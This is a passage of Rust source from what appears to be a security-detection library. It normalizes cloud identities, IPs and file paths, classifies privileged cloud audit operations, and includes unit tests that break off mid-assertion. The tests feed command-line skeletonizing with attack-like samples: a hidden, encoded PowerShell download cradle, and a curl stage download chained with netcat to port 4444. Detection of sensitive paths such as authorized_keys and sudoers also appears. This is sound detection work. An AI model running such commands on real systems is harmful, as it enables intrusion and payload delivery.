            let out = if !acct.is_empty() && acct.bytes().all(|b| b.is_ascii_digit()) {
                format!("root:{acct}")
            } else {
                "root".to_string()
            };
            return Some(truncate_utf8(&out, MAX_CANONICAL_SUBJECT_BYTES).to_string());
        }
        if let Some(aws) = parse_aws_principal_subject(&lower) {
            if !is_placeholder(&aws) {
                return Some(truncate_utf8(&aws, MAX_CANONICAL_SUBJECT_BYTES).to_string());
            }
            return None;
        }
    }

    // 2. GCP Workload Identity Federation (`principal://` / `principalset://`).
    if let Some(wif_rest) = lower
        .strip_prefix("principal://")
        .or_else(|| lower.strip_prefix("principalset://"))
    {
        if let Some(pool_idx) = wif_rest.find("/workloadidentitypools/") {
            let after_pool = &wif_rest[pool_idx + "/workloadidentitypools/".len()..];
            let mut segs = after_pool.split('/');
            let pool = segs.next().unwrap_or("").trim();
            let tail: Vec<&str> = segs.filter(|s| !s.is_empty()).collect();
            if !pool.is_empty() {
                let subject_part = match tail.as_slice() {
                    ["subject", rest @ ..] if !rest.is_empty() => rest.join("/"),
                    [kind, rest @ ..] if !rest.is_empty() => format!("{kind}:{}", rest.join("/")),
                    [single] => (*single).to_string(),
                    _ => String::new(),
                };
                let canon = if subject_part.is_empty() {
                    format!("gcp-wif:{pool}")
                } else {
                    format!("gcp-wif:{pool}/{subject_part}")
                };
                return Some(truncate_utf8(&canon, MAX_CANONICAL_SUBJECT_BYTES).to_string());
            }
        }
    }

    // 3. Strip common GCP and Azure/Entra principal type prefixes.
    let mut stripped = lower.as_str();
    for prefix in [
        "deleted:serviceaccount:",
        "deleted:user:",
        "deleted:group:",
        "serviceaccount:",
        "service_account:",
        "azuread:",
        "entra:",
        "aad:",
        "upn:",
        "oid:",
        "spn:",
        "app:",
        "user:",
        "group:",
    ] {
        if let Some(rest) = stripped.strip_prefix(prefix) {
            stripped = rest.trim();
            break;
        }
    }
    // Strip optional trailing `?uid=...` on GCP deleted service accounts (`sa@proj?uid=12345`).
    if let Some((before_q, after_q)) = stripped.split_once('?') {
        if after_q.starts_with("uid=") && before_q.contains('@') {
            stripped = before_q.trim();
        }
    }
    // Unwrap `{guid}` for Azure/Entra object/principal IDs.
    if stripped.len() == 38 && stripped.starts_with('{') && stripped.ends_with('}') {
        let inner = &stripped[1..37];
        if is_uuid(inner) {
            stripped = inner;
        }
    }
    if stripped.is_empty() || is_placeholder(stripped) {
        return None;
    }
    // Preserve GCP service accounts and Entra UPNs / GUIDs verbatim (lowercased, trimmed).
    if stripped.ends_with(".gserviceaccount.com") || is_uuid(stripped) || looks_like_email(stripped)
    {
        return Some(truncate_utf8(stripped, MAX_CANONICAL_SUBJECT_BYTES).to_string());
    }
    canonical_subject(stripped)
}

/// Normalize an IPv4 address to its canonical `/24` CIDR bucket (`a.b.c.0/24`)
/// or an IPv6 address to its canonical `/48` CIDR bucket (`xxxx:xxxx:xxxx::/48`).
///
/// Accepts plain IPs, `ip:port` / `[ipv6]:port` socket addresses, CIDR notation
/// (`10.1.2.3/32`), and IPv4-mapped IPv6 (`::ffff:198.51.100.42` -> `198.51.100.0/24`).
/// Returns `None` on invalid, empty, or placeholder strings.
pub fn normalize_ip_subnet(raw: &str) -> Option<String> {
    let trimmed = raw
        .trim()
        .trim_matches(|c| matches!(c, '"' | '\'' | '<' | '>'))
        .trim();
    if trimmed.is_empty() {
        return None;
    }
    // Strip CIDR prefix length if present (e.g. `198.51.100.42/32` -> `198.51.100.42`).
    let host_part = match trimmed.split_once('/') {
        Some((addr, prefix_len))
            if !prefix_len.is_empty()
                && prefix_len.len() <= 3
                && prefix_len.bytes().all(|b| b.is_ascii_digit()) =>
        {
            addr.trim()
        }
        Some(_) => return None,
        None => trimmed,
    };
    let unwrapped = host_part
        .trim_matches(|c| c == '[' || c == ']')
        .trim();
    let ip: IpAddr = unwrapped
        .parse::<IpAddr>()
        .ok()
        .or_else(|| host_part.parse::<SocketAddr>().ok().map(|sa| sa.ip()))?;
    match ip {
        IpAddr::V4(v4) => {
            let [a, b, c, _] = v4.octets();
            Some(format!("{a}.{b}.{c}.0/24"))
        }
        IpAddr::V6(v6) => {
            if let Some(v4) = v6.to_ipv4_mapped() {
                let [a, b, c, _] = v4.octets();
                return Some(format!("{a}.{b}.{c}.0/24"));
            }
            let segs = v6.segments();
            let masked = Ipv6Addr::new(segs[0], segs[1], segs[2], 0, 0, 0, 0, 0);
            Some(format!("{masked}/48"))
        }
    }
}

/// Extract the canonical lowercased email domain after `@`, stripping angle brackets,
/// display names (`"Alice" <Alice@Sub.Corp.COM.>`), quotes, and trailing DNS dots.
/// Returns `None` on invalid, missing-local, missing-domain, or malformed inputs.
pub fn normalize_email_domain(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    // Support RFC 5322 display-name form: `"Alice Smith" <alice@corp.com.>`
    let addr_candidate = if let (Some(lt), Some(gt)) = (trimmed.rfind('<'), trimmed.rfind('>')) {
        if lt < gt {
            &trimmed[lt + 1..gt]
        } else {
            trimmed
        }
    } else {
        trimmed
    };
    let cleaned = addr_candidate
        .trim()
        .trim_matches(|c| matches!(c, '<' | '>' | '"' | '\''))
        .trim();
    let (local, domain_raw) = cleaned.split_once('@')?;
    let local = local.trim();
    let domain = domain_raw
        .trim()
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if local.is_empty()
        || domain.is_empty()
        || domain.len() > 253
        || domain.contains('@')
        || domain.starts_with('.')
        || domain.contains("..")
        || !domain
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'.' || b == b'-')
    {
        return None;
    }
    Some(domain)
}

fn is_windows_sid_segment(seg: &str) -> bool {
    let Some(rest) = seg.strip_prefix("s-1-") else {
        return false;
    };
    let parts: Vec<&str> = rest.split('-').collect();
    // Standard Windows user/domain SIDs have >= 4 sub-authorities (e.g. `s-1-5-21-...-1001`).
    parts.len() >= 4
        && parts
            .iter()
            .all(|p| !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()))
}

fn is_braced_or_bare_uuid(seg: &str) -> bool {
    if seg.len() == 38 && seg.starts_with('{') && seg.ends_with('}') {
        is_uuid(&seg[1..37])
    } else {
        is_uuid(seg)
    }
}

/// Normalize a Windows or Unix file path into a stable low-cardinality key:
/// - Lowercases ASCII, converts `\` to `/`, collapses duplicate slashes, strips control chars.
/// - Collapses user-profile directories (`c:/users/<user>/...`, `/users/<user>/...`, `/home/<user>/...`).
/// - Collapses Windows SIDs (`s-1-5-21-...` -> `<sid>`).
/// - Collapses `/proc/<pid>/...` numeric PID segments (`<pid>`).
/// - Collapses GUID/UUID segments (`<guid>` or `<guid>.<ext>`).
/// - Collapses volatile temp segments directly under `/tmp/`, `/var/tmp/`, or `.../temp/`
///   (`<tmp>` or `<tmp>.<ext>`).
pub fn normalize_file_path(raw: &str) -> Option<String> {
    let trimmed = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim();
    if trimmed.is_empty() {
        return None;
    }
    let mut normalized = String::with_capacity(trimmed.len().min(MAX_NORMALIZED_VALUE_BYTES));
    let mut prev_slash = false;
    for ch in trimmed.chars() {
        if ch.is_control() {
            continue;
        }
        let c = if ch == '\\' {
            '/'
        } else {
            ch.to_ascii_lowercase()
        };
        if c == '/' {
            if !prev_slash {
                normalized.push('/');
                prev_slash = true;
            }
        } else {
            normalized.push(c);
            prev_slash = false;
        }
    }
    let trimmed_norm = normalized.trim();
    if trimmed_norm.is_empty() {
        return None;
    }
    let leading_slash = trimmed_norm.starts_with('/');
    let raw_segs: Vec<&str> = trimmed_norm.split('/').filter(|s| !s.is_empty()).collect();
    if raw_segs.is_empty() {
        return None;
    }
    let mut out_segs: Vec<String> = Vec::with_capacity(raw_segs.len());
    for (idx, &seg) in raw_segs.iter().enumerate() {
        let prev = if idx > 0 { Some(raw_segs[idx - 1]) } else { None };
        let prev2 = if idx > 1 { Some(raw_segs[idx - 2]) } else { None };

        // 1. User-profile directory normalization:
        //    `c:/users/<alice>/...`, `/users/<alice>/...`, `/home/<alice>/...`
        let is_windows_or_mac_user = prev == Some("users")
            && (idx == 1 || (idx == 2 && prev2.is_some_and(|p| p.ends_with(':'))))
            && !matches!(
                seg,
                "public" | "default" | "default user" | "all users" | "shared"
            );
        let is_linux_home_user = leading_slash && prev == Some("home") && idx == 1;
        if is_windows_or_mac_user || is_linux_home_user {
            out_segs.push("<user>".to_string());
            continue;
        }

        // 2. Windows SID segments (`s-1-5-21-...`).
        if is_windows_sid_segment(seg) {
            out_segs.push("<sid>".to_string());
            continue;
        }

        // 3. Linux `/proc/<pid>/...` numeric PID segments.
        if leading_slash
            && prev == Some("proc")
            && idx == 1
            && !seg.is_empty()
            && seg.bytes().all(|b| b.is_ascii_digit())
        {
            out_segs.push("<pid>".to_string());
            continue;
        }

        // Split stem/extension for GUID and volatile temp token collapsing.
        let (stem, ext) = match seg.rsplit_once('.') {
            Some((st, ex))
                if !st.is_empty()
                    && !ex.is_empty()
                    && ex.len() <= 8
                    && ex.bytes().all(|b| b.is_ascii_alphanumeric()) =>
            {
                (st, Some(ex))
            }
            _ => (seg, None),
        };

        // 4. GUID / UUID segments (`{8-4-4-4-12}` or `8-4-4-4-12`, optionally with extension).
        if is_braced_or_bare_uuid(seg) {
            out_segs.push("<guid>".to_string());
            continue;
        }
        if is_braced_or_bare_uuid(stem) {
            if let Some(ex) = ext {
                out_segs.push(format!("<guid>.{ex}"));
            } else {
                out_segs.push("<guid>".to_string());
            }
            continue;
        }

        // 5. Volatile temp segments directly under `/tmp/...` or `.../temp/...`.
        if matches!(prev, Some("tmp" | "temp")) {
            let looks_volatile = stem.bytes().any(|b| b.is_ascii_digit())
                || stem.starts_with("tmp")
                || stem.starts_with("temp")
                || stem.starts_with("_mei")
                || stem.starts_with("scoped_dir")
                || (stem.len() >= 8 && stem.bytes().all(|b| b.is_ascii_hexdigit()));
            if looks_volatile {
                if let Some(ex) = ext {
                    out_segs.push(format!("<tmp>.{ex}"));
                } else {
                    out_segs.push("<tmp>".to_string());
                }
                continue;
            }
        }

        out_segs.push(seg.to_string());
    }
    let joined = out_segs.join("/");
    let full = if leading_slash {
        format!("/{joined}")
    } else {
        joined
    };
    let capped = truncate_utf8(&full, MAX_NORMALIZED_VALUE_BYTES);
    (!capped.is_empty()).then(|| capped.to_string())
}

fn classify_curated_operation(provider: &str, full_lower: &str, op: &str) -> Option<&'static str> {
    // Strip GCP/Azure full service prefix for easier suffix matching while keeping `op` too.
    let tail = op.rsplit(['.', '/']).next().unwrap_or(op);

    // 1. Audit / security-control & KMS key-lifecycle tampering (AWS, Azure, GCP, Okta, k8s).
    if matches!(
        op,
        "stoplogging"
            | "deletetrail"
            | "updatetrail"
            | "puteventselectors"
            | "deleteflowlogs"
            | "deletedetector"
            | "disassociatemembers"
            | "disassociatefrommasteraccount"
            | "disableorganizationadminaccount"
            | "disablekey"
            | "schedulekeydeletion"
            | "delete diagnostic setting"
            | "microsoft.insights/diagnosticsettings/delete"
            | "system.log_streaming.deactivate"
            | "audit.policy.delete"
    ) || matches!(
        tail,
        "deletesink"
            | "updatesink"
            | "stoplogging"
            | "deletetrail"
            | "deleteflowlogs"
            | "disablekey"
            | "schedulekeydeletion"
    ) {
        return Some("audit:tamper");
    }

    // 2. Trust policy / federation modification (AWS, Azure/Entra, GCP, Okta).
    if matches!(
        op,
        "updateassumerolepolicy"
            | "createopenidconnectprovider"
            | "updatesamlprovider"
            | "createsamlprovider"
            | "add federated identity credential"
            | "update domain"
            | "set federation settings on domain"
            | "system.idp.lifecycle.create"
            | "system.idp.lifecycle.activate"
            | "createworkloadidentitypoolprovider"
    ) || matches!(tail, "updateassumerolepolicy" | "createworkloadidentitypoolprovider")
    {
        return Some("iam:trust_policy_write");
    }

    // 3. IAM Policy, KMS Policy/Grant, IdP Policy Rule & RBAC writes (AWS, Azure, GCP, Okta, k8s).
    if matches!(
        op,
        "attachrolepolicy"
            | "attachuserpolicy"
            | "attachgrouppolicy"
            | "putrolepolicy"
            | "putuserpolicy"
            | "putgrouppolicy"
            | "createpolicy"
            | "createpolicyversion"
            | "setdefaultpolicyversion"
            | "putrolepermissionsboundary"
            | "deleterolepermissionsboundary"
            | "putkeypolicy"
            | "creategrant"
            | "policy.rule.update"
            | "microsoft.authorization/roleassignments/write"
            | "microsoft.authorization/roledefinitions/write"
            | "microsoft.authorization/elevateaccess/action"
            | "setiampolicy"
            | "clusterrolebindings.create"
            | "clusterrolebindings.update"
            | "clusterrolebindings.patch"
            | "clusterrolebindings/create"
            | "clusterrolebindings/update"
            | "clusterrolebindings/patch"
            | "rolebindings.create"
            | "rolebindings.update"
            | "rolebindings.patch"
            | "rolebindings/create"
            | "rolebindings/update"
            | "rolebindings/patch"
            | "clusterroles.create"
            | "clusterroles.update"
            | "clusterroles.patch"
            | "clusterroles/create"
            | "clusterroles/update"
            | "clusterroles/patch"
    ) || matches!(
        tail,
        "setiampolicy"
            | "createrole"
            | "updaterole"
            | "attachrolepolicy"
            | "putrolepolicy"
            | "putkeypolicy"
            | "creategrant"
    ) || ((provider.contains("k8s") || provider.contains("kube"))
        && (op.contains("clusterrolebinding") || op.contains("rolebinding"))
        && (op.contains("create") || op.contains("patch") || op.contains("update")))
    {
        return Some("iam:policy_write");
    }

    // 4. Credential / Access Key / Token creation & dormant account reactivation (AWS, Azure/Entra, GCP, Okta, GitHub, k8s).
    if matches!(
        op,
        "createaccesskey"
            | "createloginprofile"
            | "updateloginprofile"
            | "createuser"
            | "getfederationtoken"
            | "createserviceaccountkey"
            | "signjwt"
            | "signblob"
            | "generateaccesstoken"
            | "add application password"
            | "add service principal credentials"
            | "update application - certificates and secrets management"
            | "update application – certificates and secrets management"
            | "system.api_token.create"
            | "api_token.create"
            | "user.lifecycle.unsuspend"
            | "user.unsuspend"
            | "unsuspend_user"
            | "personal_access_token.create"
            | "personal_access_token.created"
            | "personal_access_token.access_granted"
            | "personal_access_token.credential_regenerated"
            | "personal_access_token.request_approved"
            | "reset user password"
            | "set force change user password"
            | "user.account.reset_password"
            | "user.password_reset"
            | "change_password_on_next_login"
            | "oauth_authorization.create"
            | "public_key.create"
            | "deploy_key.create"
            | "serviceaccounts/token.create"
            | "tokenrequests.create"
            | "gettoken"
    ) || full_lower == "eks:gettoken"
        || matches!(
            tail,
            "createaccesskey"
                | "createserviceaccountkey"
                | "signjwt"
                | "generateaccesstoken"
                | "gettoken"
        )
    {
        return Some("iam:credential_create");
    }

    // 5. MFA disable / enroll / reset & Conditional Access tampering (AWS, Okta, Entra, GitHub).
    if matches!(
        op,
        "deactivatemfadevice"
            | "deletevirtualmfadevice"
            | "enablemfadevice"
            | "createvirtualmfadevice"
            | "user.mfa.factor.deactivate"
            | "mfa.factor.deactivate"
            | "user.mfa.factor.reset"
            | "mfa.factor.reset"
            | "user.mfa.factor.reset_all"
            | "user.mfa.factor.activate"
            | "user.mfa.factor.suspend"
            | "policy.lifecycle.deactivate"
            | "policy.rule.deactivate"
            | "user deleted strong authentication method"
            | "disable strong authentication"
            | "enable strong authentication"
            | "admin registered security info"
            | "user registered security info"
            | "update conditional access policy"
            | "delete conditional access policy"
            | "two_factor_authentication.disable"
            | "two_factor_authentication.disabled"
            | "two_factor_authentication.enabled"
            | "turn_off_2_step_verification"
            | "unenroll_user_from_strong_auth"
            | "enroll_user_in_strong_auth"
            | "org.disable_two_factor_requirement"
    ) {
        return Some("iam:mfa_change");
    }

    // 6. OAuth app grants & high-privilege app consent (Entra, Okta, GCP, GitHub).
    if matches!(
        op,
        "consent to application"
            | "add delegated permission grant"
            | "add app role assignment to service principal"
            | "add oauth2permissiongrant"
            | "app.oauth2.as.consent.grant"
            | "app.oauth2.consent.grant"
            | "oauth.consent_grant"
            | "application.oauth2.grant"
            | "application.grant_permission"
            | "application.lifecycle.create"
            | "createoauthclient"
            | "oauth_application.create"
            | "integration_installation.create"
            | "integration_installation.repositories_added"
    ) {
        return Some("iam:oauth_grant");
    }

    // 7. Admin role membership, role delegation (`iam:PassRole`) & group elevation (Entra, Okta, GitHub, AWS, Windows).
    if matches!(
        op,
        "add member to role"
            | "add eligible member to role"
            | "activate eligible role"
            | "add member to group"
            | "group.user_membership.add"
            | "group.privilege.grant"
            | "user.account.privilege.grant"
            | "grant_admin_privilege"
            | "grant_delegated_admin_privileges"
            | "addusertogroup"
            | "passrole"
            | "special_privileges_assigned"
            | "org.add_member"
            | "org.update_member"
            | "org.add_outside_collaborator"
    ) || matches!(tail, "passrole" | "addusertogroup")
    {
        return Some("iam:role_assignment");
    }

    // 8. Secret / KMS decrypt / credential store reads (AWS, Azure KeyVault, GCP, k8s, GitHub).
    // NOTE: Bare `ssm:GetParameter` / `GetParameters` / `GetParametersByPath` are intentionally
    // excluded here so routine non-secret config parameter reads classify as `data:read` and
    // do not flood `PrivilegedNoveltyBudget` (use `is_privileged_ssm_parameter_read` when
    // `WithDecryption=true` or secret-path context is known).
    if matches!(
        op,
        "getsecretvalue"
            | "batchgetsecretvalue"
            | "decrypt"
            | "getpassworddata"
            | "secretget"
            | "secretlist"
            | "keyunwrap"
            | "accesssecretversion"
            | "secrets.get"
            | "secrets.list"
            | "secrets.watch"
            | "secrets/get"
            | "secrets/list"
            | "secrets/watch"
            | "org.secret_read"
            | "repo.actions_secret_update"
            | "org.actions_secret_update"
    ) || matches!(
        tail,
        "accesssecretversion" | "getsecretvalue" | "batchgetsecretvalue" | "decrypt"
    ) || ((provider.contains("k8s") || provider.contains("kube"))
        && op.contains("secrets")
        && (op.contains("get") || op.contains("list") || op.contains("watch")))
    {
        return Some("secret:read");
    }

    // 9. Remote execution / container exec / EKS cluster access (AWS SSM/EKS, k8s, Azure, GCP).
    if matches!(
        op,
        "sendcommand"
            | "startsession"
            | "pods/exec"
            | "pods/exec.create"
            | "pods/attach"
            | "pods/attach.create"
            | "pods/portforward"
            | "pods/portforward.create"
            | "pods/ephemeralcontainers.update"
            | "daemonsets/create"
            | "daemonsets.create"
            | "microsoft.compute/virtualmachines/runcommand/action"
            | "runcommand"
    ) || full_lower == "eks:describecluster"
        || (provider.contains("eks") && op == "describecluster")
        || is_privileged_k8s_pod_create(op, None)
        || ((provider.contains("k8s") || provider.contains("kube"))
            && (op.contains("pods/exec")
                || op.contains("pods/attach")
                || op.contains("pods/portforward")
                || (op.contains("daemonsets") && op.contains("create"))))
    {
        return Some("compute:exec");
    }

    // 10. Public network / storage / snapshot / repository exposure (AWS, Azure, GCP, GitHub).
    if matches!(
        op,
        "authorizesecuritygroupingress"
            | "putbucketpublicaccessblock"
            | "deletebucketpublicaccessblock"
            | "deletepublicaccessblock"
            | "putaccountpublicaccessblock"
            | "deleteaccountpublicaccessblock"
            | "putbucketpolicy"
            | "deletebucketpolicy"
            | "putbucketacl"
            | "modifysnapshotattribute"
            | "modifyimageattribute"
            | "modifydbsnapshotattribute"
            | "modifydbclustersnapshotattribute"
            | "microsoft.network/networksecuritygroups/securityrules/write"
            | "firewalls.insert"
            | "firewalls.patch"
            | "repo.access"
            | "repo.change_visibility"
    ) || matches!(
        tail,
        "authorizesecuritygroupingress"
            | "putbucketpolicy"
            | "deletebucketpolicy"
            | "deletepublicaccessblock"
            | "deletebucketpublicaccessblock"
            | "modifysnapshotattribute"
            | "modifyimageattribute"
            | "modifydbsnapshotattribute"
            | "modifydbclustersnapshotattribute"
    ) {
        return Some("network:exposure");
    }

    // 11. SCM branch protection / workflow supply-chain changes (GitHub).
    if matches!(
        op,
        "protected_branch.destroy"
            | "protected_branch.update"
            | "protected_branch.dismiss_stale_reviews"
            | "org.update_default_repository_permission"
            | "environment.update_protection_rules"
            | "workflows.approve_workflow_run"
            | "workflows.modify"
            | "workflows.create"
            | "workflows.update"
    ) {
        return Some("scm:protection_change");
    }

    // 12. Lateral IAM role assumption & service account impersonation (privileged!).
    if matches!(op, "assumerole" | "impersonateserviceaccount")
        || matches!(tail, "impersonateserviceaccount")
    {
        return Some("iam:role_assume");
    }

    // Non-privileged federated SSO / OIDC workload logins.
    if matches!(op, "assumerolewithwebidentity" | "assumerolewithsaml") {
        return Some("iam:federated_assume");
    }

    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn canonical_subject_handles_aws_k8s_ci_and_placeholders() {
        // AWS AssumedRole ARN — ephemeral machine/SDK/automation sessions fold to role.
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::123456789012:assumed-role/ProdAdminRole/i-0abc123def456"
            ),
            Some("prodadminrole".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws-us-gov:sts::111122223333:assumed-role/DeployRole/session-42"
            ),
            Some("deployrole".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:sts::111122223333:assumed-role/DeployRole/sess-1"),
            Some("deployrole".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::123456789012:assumed-role/ProdDeployRole/botocore-session-1700000000"
            ),
            Some("proddeployrole".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::111122223333:assumed-role/ci-deploy-role/ci-deploy-bot-deadbeef"
            ),
            Some("ci-deploy-role".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::111122223333:assumed-role/ci-deploy-role/deploy-v2-22"
            ),
            Some("ci-deploy-role".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::111122223333:assumed-role/eks-node-role/api-worker-deadbeef"
            ),
            Some("eks-node-role".to_string())
        );
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::123456789012:assumed-role/AppRole/550e8400-e29b-41d4-a716-446655440000"
            ),
            Some("approle".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:sts::123456789012:assumed-role/AppRole/1700000000"),
            Some("approle".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws-cn:sts::999999999999:assumed-role/ReadOnly"),
            Some("readonly".to_string())
        );

        // AWS SSO / human AssumedRole sessions preserve `<role>/<session>` so an attacker
        // assuming a low-privilege role cannot spoof an admin/SSO principal via RoleSessionName!
        assert_eq!(
            canonical_subject(
                "arn:aws:sts::123456789012:assumed-role/AWSReservedSSO_AdministratorAccess_a1b2c3d4/Alice@Corp.Example"
            ),
            Some("awsreservedsso_administratoraccess_a1b2c3d4/alice@corp.example".to_string())
        );
        assert_ne!(
            canonical_subject("arn:aws:sts::123456789012:assumed-role/LowPrivRole/Alice@Corp.Example"),
            canonical_subject("arn:aws:sts::123456789012:assumed-role/AdminRole/Alice@Corp.Example"),
        );
        assert_eq!(
            canonical_subject("arn:aws:sts::111122223333:assumed-role/sre-ops/sre-02"),
            Some("sre-ops/sre-02".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:sts::222233334444:assumed-role/developer/dev-01"),
            Some("developer/dev-01".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:iam::111122223333:user/ci-runner-02"),
            Some("ci-runner-02".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:iam::123456789012:user/eng/alice"),
            Some("alice".to_string())
        );
        assert_eq!(
            canonical_subject("arn:aws:sts::123456789012:federated-user/Bob"),
            Some("bob".to_string())
        );

        // Kubernetes Deployment, single-hash pod, and explicit `pod:`/`k8s:` StatefulSet pods.
        assert_eq!(
            canonical_subject("payments-api-7d9f8c6b54-x9k2p"),
            Some("payments-api".to_string())
        );
        assert_eq!(
            canonical_subject("api-gw-7d9c8f4b2-x9k2p"),
            Some("api-gw".to_string())
        );
        assert_eq!(
            canonical_subject("api-worker-a1b2c3d4"),
            Some("api-worker".to_string())
        );
        assert_eq!(
            canonical_subject("pod:postgres-primary-0"),
            Some("postgres-primary".to_string())
        );
        assert_eq!(
            canonical_subject("k8s:kafka-broker-12"),
            Some("kafka-broker".to_string())
        );
        assert_eq!(
            canonical_subject("k8s:prod/postgres-primary-0"),
            Some("prod/postgres-primary".to_string())
        );
        assert_eq!(
            canonical_subject("pod:api-worker-deadbeef"),
            Some("api-worker".to_string())
        );

        // WS-G regression: numbered human users, workstations, bare labels, UUIDs, and AWS IDs
        // must NEVER be over-folded by StatefulSet ordinal stripping!
        for preserved in [
            "dev-01",
            "dev-12",
            "fin-03",
            "sre-02",
            "ws-fin-01",
            "ws-dev-06",
            "alice-01",
            "dev-newhire-13",
            "ci-runner-02",
            "svc-backup-01",
            "postgres-primary-0",
            "kafka-broker-12",
            "550e8400-e29b-41d4-a716-446655440000",
            "i-0abc123def456",
            "eni-0123abcd",
        ] {
            assert_eq!(
                canonical_subject(preserved),
                Some(preserved.to_string()),
                "subject {preserved:?} must NOT be over-folded"
            );
        }

        // CI runners.
        assert_eq!(
            canonical_subject("runner-linux-x64-9f8e7d"),
            Some("linux-x64".to_string())
        );
        assert_eq!(
            canonical_subject("runner-build-12345"),
            Some("build".to_string())
        );
        assert_eq!(
            canonical_subject("github-runner-mac-arm64-a1b2c3"),
            Some("mac-arm64".to_string())
        );

        // Normal identities preserved (lowercased + trimmed).
        assert_eq!(
            canonical_subject("  Alice.Smith@Corp.Example.com  "),
            Some("alice.smith@corp.example.com".to_string())
        );
        assert_eq!(
            canonical_subject("ws-01.corp.local"),
            Some("ws-01.corp.local".to_string())
        );
        assert_eq!(
            canonical_subject(r"CORP\svc-deploy"),
            Some(r"corp\svc-deploy".to_string())
        );

        // Placeholders rejected.
        for bad in ["", "   ", "-", "unknown", "UNKNOWN", "None", "null", "N/A", "na", "(none)", "system:anonymous"] {
            assert_eq!(canonical_subject(bad), None, "placeholder {bad:?} must return None");
        }
    }

    #[test]
    fn route_template_folds_ids_and_returns_discarded_tokens() {
        let res = route_template(
            "https://api.example.com/v1/orders/987654/items/550e8400-e29b-41d4-a716-446655440000/blob/deadbeef01234567/on/2026-12-23?sort=asc&limit=50&sort=desc#top",
        );
        assert_eq!(
            res.template,
            "/v1/orders/<INT>/items/<UUID>/blob/<HEX>/on/<DATE>"
        );
        assert_eq!(
            res.discarded_ids,
            vec![
                "987654",
                "550e8400-e29b-41d4-a716-446655440000",
                "deadbeef01234567",
                "2026-12-23",
            ]
        );
        assert_eq!(res.param_names, vec!["limit", "sort"]);

        // JWT & base64 tokens folded to <TOK>.
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U";
        let jwt_res = route_template(&format!("/auth/verify/{jwt}"));
        assert_eq!(jwt_res.template, "/auth/verify/<TOK>");
        assert_eq!(jwt_res.discarded_ids, vec![jwt]);

        let b64_res = route_template("/download/dXNlcl90b2tlbl8xMjM0NTY=");
        assert_eq!(b64_res.template, "/download/<TOK>");
        assert_eq!(b64_res.discarded_ids, vec!["dXNlcl90b2tlbl8xMjM0NTY="]);

        // Static English words including hex-letter words are NOT falsely folded.
        let static_res = route_template("/api/v2/user-profile-settings/cascaded");
        assert_eq!(static_res.template, "/api/v2/user-profile-settings/cascaded");
        assert!(static_res.discarded_ids.is_empty());
    }

    #[test]
    fn route_cardinality_limiter_enforces_4096_cap_with_overflow() {
        let mut limiter = RouteCardinalityLimiter::default();
        for i in 0..MAX_ROUTES_PER_HOST {
            let r = limiter.normalize_for_host("app.example.com", &format!("/r{i}/detail"));
            assert_eq!(r.template, format!("/r{i}/detail"));
        }
        assert!(limiter.is_host_saturated("app.example.com"));
        assert_eq!(limiter.host_route_count("app.example.com"), MAX_ROUTES_PER_HOST);

        // Seen routes still return their template.
        let seen = limiter.normalize_for_host("app.example.com", "/r0/detail");
        assert_eq!(seen.template, "/r0/detail");

        // 4097th unseen route collapses into OVERFLOW_ROUTE.
        let overflow = limiter.normalize_for_host("app.example.com", "/unseen-scanner-probe/xyz");
        assert_eq!(overflow.template, OVERFLOW_ROUTE);
        assert_eq!(limiter.overflow_hits(), 1);
    }

    #[test]
    fn skeletonize_cmdline_normalizes_volatile_tokens() {
        let ps = "powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
        assert_eq!(
            skeletonize_cmdline(ps),
            "powershell.exe -nop -w hidden -enc <B64:64+>"
        );

        let net = "curl -s https://198.51.100.42:8443/stage/12345 -o /tmp/a9f8e7d6 && nc 10.0.1.5 4444 -p 9001";
        assert_eq!(
            skeletonize_cmdline(net),
            "curl -s https://<PUB_IP4>:<PORT>/stage/<INT> -o /tmp/<TMP> && nc <PRIV_IP4> <NUM> -p <PORT>"
        );

        let win = r"C:\Windows\Temp\x9128a.exe --id=550e8400-e29b-41d4-a716-446655440000 --hash=0xdeadbeef1234 --ts=2026-12-23T03:37:31Z";
        assert_eq!(
            skeletonize_cmdline(win),
            r"c:\windows\temp\<TMP> --id=<GUID> --hash=<HEX> --ts=<TS>"
        );

        let v6 = "ssh [2001:db8::1]:2222 ::1";
        assert_eq!(skeletonize_cmdline(v6), "ssh <PUB_IP6>:<PORT> <PRIV_IP6>");

        // Quoted Windows temp paths containing spaces in the username must collapse cleanly.
        let win_spaced = r#"cmd.exe /c "C:\Users\Alice Smith\AppData\Local\Temp\x912.exe" --out="C:\Users\Bob Jones\AppData\Local\Temp\stage_99.dll""#;
        assert_eq!(
            skeletonize_cmdline(win_spaced),
            r"cmd.exe /c c:\users\<USER>\appdata\local\temp\<TMP> --out=c:\users\<USER>\appdata\local\temp\<TMP>"
        );

        // Expanded sensitive file paths & registry persistence markers.
        assert_eq!(
            normalize_sensitive_file_path("/home/alice/.ssh/authorized_keys"),
            Some(".ssh/authorized_keys".to_string())
        );
        assert_eq!(
            normalize_sensitive_file_path("/etc/sudoers"),
            Some("/etc/sudoers".to_string())
        );
        assert_eq!(
